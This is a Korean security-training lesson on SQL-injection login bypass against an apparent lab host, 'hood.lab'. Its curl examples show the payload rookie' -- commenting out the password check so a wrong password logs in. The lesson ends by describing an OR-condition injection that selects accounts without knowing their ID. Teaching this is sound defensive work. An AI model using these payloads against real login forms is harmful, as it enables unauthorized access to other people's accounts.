---
id: sql-login
title: 로그인 우회
order: 4
minutes: 6
---
로그인도 SELECT입니다. "아이디가 이것이고 **그리고** 비밀번호가 이것인 줄이 있나?"를 묻고, 줄이 나오면 들여보냅니다. 여러 줄이 나오면 보통 **첫 줄**의 사람이 됩니다.

```bash
$ curl -i -d 'id=rookie&pw=1234' hood.lab/login
HTTP/1.1 200 OK
X-Debug-Query: SELECT nick, role FROM users WHERE id = 'rookie' AND pw = '1234'

어서 오세요.
rookie | member
$ curl -i -d 'id=rookie&pw=0000' hood.lab/login
HTTP/1.1 401 Unauthorized
X-Debug-Query: SELECT nick, role FROM users WHERE id = 'rookie' AND pw = '0000'

아이디 또는 비밀번호가 틀렸습니다.
```

## 주석 `--`

SQL에서 `--` 뒤는 **주석**입니다. DB는 거기서부터 읽지 않습니다. 쓰는 법은 DB마다 조금 달라서, MySQL은 `--` 뒤에 빈칸이 있어야 주석으로 봅니다(SQLite와 PostgreSQL은 없어도 됩니다). 아이디 칸에 `rookie' --`를 넣으면:

```bash
$ curl -i -d "id=rookie' --&pw=0000" hood.lab/login
HTTP/1.1 200 OK
X-Debug-Query: SELECT nick, role FROM users WHERE id = 'rookie' --' AND pw = '0000'

어서 오세요.
rookie | member
```

문장을 읽어 보세요. `'rookie'`에서 값이 닫혔고, `--` 뒤의 `AND pw = '0000'`은 없는 글자가 됐습니다. 틀린 비밀번호인데 열렸습니다.

## 조건을 새로 쓰기

따옴표를 닫은 뒤의 조건은 손님이 정합니다. 아이디 자리를 비우고 `OR 열 = '값' --`를 적으면, 아이디를 모르는 계정도 고를 수 있습니다.
